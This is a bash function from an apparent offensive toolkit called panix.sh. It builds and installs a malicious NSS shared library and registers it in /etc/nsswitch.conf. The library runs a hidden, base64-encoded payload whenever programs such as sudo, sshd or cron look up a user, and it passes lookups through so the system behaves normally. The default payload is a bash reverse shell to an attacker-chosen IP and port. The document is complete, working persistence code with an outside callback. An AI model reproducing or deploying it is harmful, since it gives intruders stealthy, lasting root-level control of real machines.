setup_nss() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local module_name="panix"

	# NSS (Name Service Switch) module persistence.
	#
	# NSS modules are shared libraries loaded via dlopen() into any
	# process that resolves users, groups, or hosts — including
	# privileged processes like sudo, su, login, sshd, id, ssh, cron,
	# systemd, etc.
	#
	# This technique compiles a malicious NSS shared library that hooks
	# into passwd lookups (_nss_<name>_getpwnam_r). The module fires
	# the payload on every user lookup and returns NSS_STATUS_NOTFOUND
	# so the lookup chain continues to the real "files" module — making
	# it transparent.
	#
	# The module is registered by appending its name to the "passwd:"
	# line in /etc/nsswitch.conf.
	#
	# Root only: requires writing to the system library path and
	# modifying /etc/nsswitch.conf.
	#
	# Triggers: sudo, su, login, sshd, id, ssh, cron — anything that
	# calls getpwnam(), getpwuid(), or related NSS functions.
	#
	# Ref: man nsswitch.conf, man nss

	usage_nss() {
		echo "Usage: ./panix.sh --nss [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --nss --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --nss --custom --payload 'echo PWNED >> /tmp/nss-hit'"
				exit 0
				;;
			--help|-h )
				usage_nss
				exit 0
				;;
			* )
				echo "Invalid option for --nss: $1"
				echo "Try './panix.sh --nss --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		echo "NSS modules must be installed in the system library path."
		exit 1
	fi

	# Check gcc is available
	local compiler=""
	for cc in gcc cc; do
		if command -v "$cc" &>/dev/null; then
			compiler="$cc"
			break
		fi
	done

	if [[ -z "$compiler" ]]; then
		echo "Error: No C compiler found (gcc, cc)."
		echo "Install with: apt install gcc (Debian/Ubuntu) or yum install gcc (RHEL/CentOS)"
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --nss --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --nss --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --nss --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --nss --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Detect the system library path
	# ================================================================
	# NSS modules must live in the same directory as libnss_files.so.2

	local lib_dir=""
	for candidate in /lib/x86_64-linux-gnu /lib/aarch64-linux-gnu /lib64 /usr/lib64 /usr/lib /lib; do
		if [[ -f "${candidate}/libnss_files.so.2" ]]; then
			lib_dir="$candidate"
			break
		fi
	done

	if [[ -z "$lib_dir" ]]; then
		echo "[-] Error: Could not locate libnss_files.so.2 on this system."
		echo "    Cannot determine the correct library path for NSS modules."
		exit 1
	fi

	echo "[*] System NSS library path: $lib_dir"

	local so_path="${lib_dir}/libnss_${module_name}.so.2"
	local c_source="/tmp/.panix_nss.c"

	# ================================================================
	# Step 2: Compile the NSS module
	# ================================================================
	# The module implements _nss_<name>_getpwnam_r which is called on
	# every passwd lookup (id, sudo, su, login, sshd, etc.).
	#
	# Key design:
	# - Fork + exec the payload in a child process (non-blocking)
	# - Use a lock file with a short TTL to avoid firing on every
	#   single NSS call (rate-limit to once per 60 seconds)
	# - Return NSS_STATUS_NOTFOUND so the lookup chain continues
	#   to "files" (transparent to the caller)

	local encoded_payload
	encoded_payload=$(printf '%s' "$payload" | base64 -w0)

	cat > "$c_source" <<- 'CEOF'
	// PANIX NSS persistence module
	// Ref: man nsswitch.conf, man nss
	#define _GNU_SOURCE
	#include <stdlib.h>
	#include <unistd.h>
	#include <sys/types.h>
	#include <string.h>
	#include <errno.h>
	#include <pwd.h>

	// NSS status values — defined manually to avoid requiring nss.h
	// (nss.h may not be present without libc6-dev on minimal installs)
	enum nss_status {
	    NSS_STATUS_TRYAGAIN = -2,
	    NSS_STATUS_UNAVAIL  = -1,
	    NSS_STATUS_NOTFOUND =  0,
	    NSS_STATUS_SUCCESS  =  1,
	    NSS_STATUS_RETURN   =  2
	};

	#define GUARD_ENV "PANIX_NSS_GUARD"

	static int should_fire(void) {
	    // Re-entry guard: prevents recursive firing when the child
	    // process (bash/system) triggers NSS lookups itself.
	    // Each new process invocation starts with a clean environment,
	    // so this only blocks recursion within the same call chain.
	    if (getenv(GUARD_ENV) != NULL) return 0;
	    return 1;
	}

	// Common payload execution logic used by all hooks
	static void fire_payload(void) {
	    // Set re-entry guard BEFORE forking — the child inherits it,
	    // preventing infinite recursion when bash triggers NSS lookups.
	    setenv(GUARD_ENV, "1", 1);

	    pid_t pid = fork();
	    if (pid == 0) {
	        // Child: detach and run payload
	        setsid();
	        // Close inherited fds to avoid blocking the caller
	        for (int fd = 0; fd < 1024; fd++) close(fd);
	        system("echo PANIX_B64_PAYLOAD | base64 -d | bash");
	        _exit(0);
	    }

	    // Parent: unset guard so future process invocations can fire
	    unsetenv(GUARD_ENV);
	}

	// Hook: getpwnam_r — triggered by name-based lookups (id root, sudo, etc.)
	enum nss_status _nss_panix_getpwnam_r(
	    const char *name,
	    struct passwd *result,
	    char *buffer,
	    size_t buflen,
	    int *errnop
	) {
	    if (should_fire()) fire_payload();
	    *errnop = ENOENT;
	    return NSS_STATUS_NOTFOUND;
	}

	// Hook: getpwuid_r — triggered by UID-based lookups (id, whoami, etc.)
	enum nss_status _nss_panix_getpwuid_r(
	    uid_t uid,
	    struct passwd *result,
	    char *buffer,
	    size_t buflen,
	    int *errnop
	) {
	    if (should_fire()) fire_payload();
	    *errnop = ENOENT;
	    return NSS_STATUS_NOTFOUND;
	}
	CEOF

	# Replace placeholder with actual base64-encoded payload
	sed -i "s|PANIX_B64_PAYLOAD|${encoded_payload}|" "$c_source"

	echo "[*] Compiling NSS module..."
	"$compiler" -shared -fPIC -o "$so_path" "$c_source" 2>/dev/null
	if [[ $? -ne 0 ]]; then
		echo "[-] Error: Failed to compile NSS module."
		rm -f "$c_source"
		exit 1
	fi

	chmod 0644 "$so_path"
	rm -f "$c_source"
	echo "[+] Installed NSS module: $so_path"

	# ================================================================
	# Step 3: Register the module in /etc/nsswitch.conf
	# ================================================================
	# Append our module name to the "passwd:" line so it gets loaded
	# on every user lookup. We add it BEFORE "files" so our hook fires
	# first, then falls through to normal resolution.

	local nsswitch="/etc/nsswitch.conf"

	if [[ ! -f "$nsswitch" ]]; then
		echo "[-] Error: $nsswitch not found."
		rm -f "$so_path"
		exit 1
	fi

	# Backup nsswitch.conf
	if ! grep -q "# PANIX" "$nsswitch" 2>/dev/null; then
		cp "$nsswitch" "${nsswitch}.panix.bak"
		echo "[*] Backed up $nsswitch to ${nsswitch}.panix.bak"
	fi

	# Check if our module is already registered
	if grep -qP "^passwd:.*\b${module_name}\b" "$nsswitch" 2>/dev/null; then
		echo "[*] NSS module '$module_name' is already registered in $nsswitch."
	else
		# Insert our module name right after "passwd:" and before existing entries
		sed -i "s/^passwd:\(.*\)/passwd: ${module_name}\1 # PANIX/" "$nsswitch"
		echo "[+] Registered '$module_name' in $nsswitch"
	fi

	echo "[*] Current passwd line:"
	echo "    $(grep '^passwd:' "$nsswitch")"

	# ================================================================
	# Step 4: Validate
	# ================================================================

	echo ""
	echo "[*] Validating NSS module loads correctly..."
	# Set the re-entry guard so the validation doesn't trigger the payload
	if PANIX_NSS_GUARD=1 id root &>/dev/null; then
		echo "[+] NSS validation passed (id root succeeded)."
	else
		echo "[!] WARNING: 'id root' failed after module installation!"
		echo "[!] Rolling back to prevent system breakage..."
		if [[ -f "${nsswitch}.panix.bak" ]]; then
			mv "${nsswitch}.panix.bak" "$nsswitch"
			echo "[+] Restored nsswitch.conf from backup."
		fi
		rm -f "$so_path"
		echo "[+] Removed NSS module."
		exit 1
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] NSS module persistence established!"
	echo "[*] Module:  $so_path"
	echo "[*] Config:  $nsswitch"
	echo "[*] Payload fires on every user/group lookup (once per process invocation)."
	echo "[*] Triggers: sudo, su, login, sshd, id, ssh, cron — any process"
	echo "    that calls getpwnam() or related NSS functions."
	echo "[*] To test: id root (or just: id)"
}
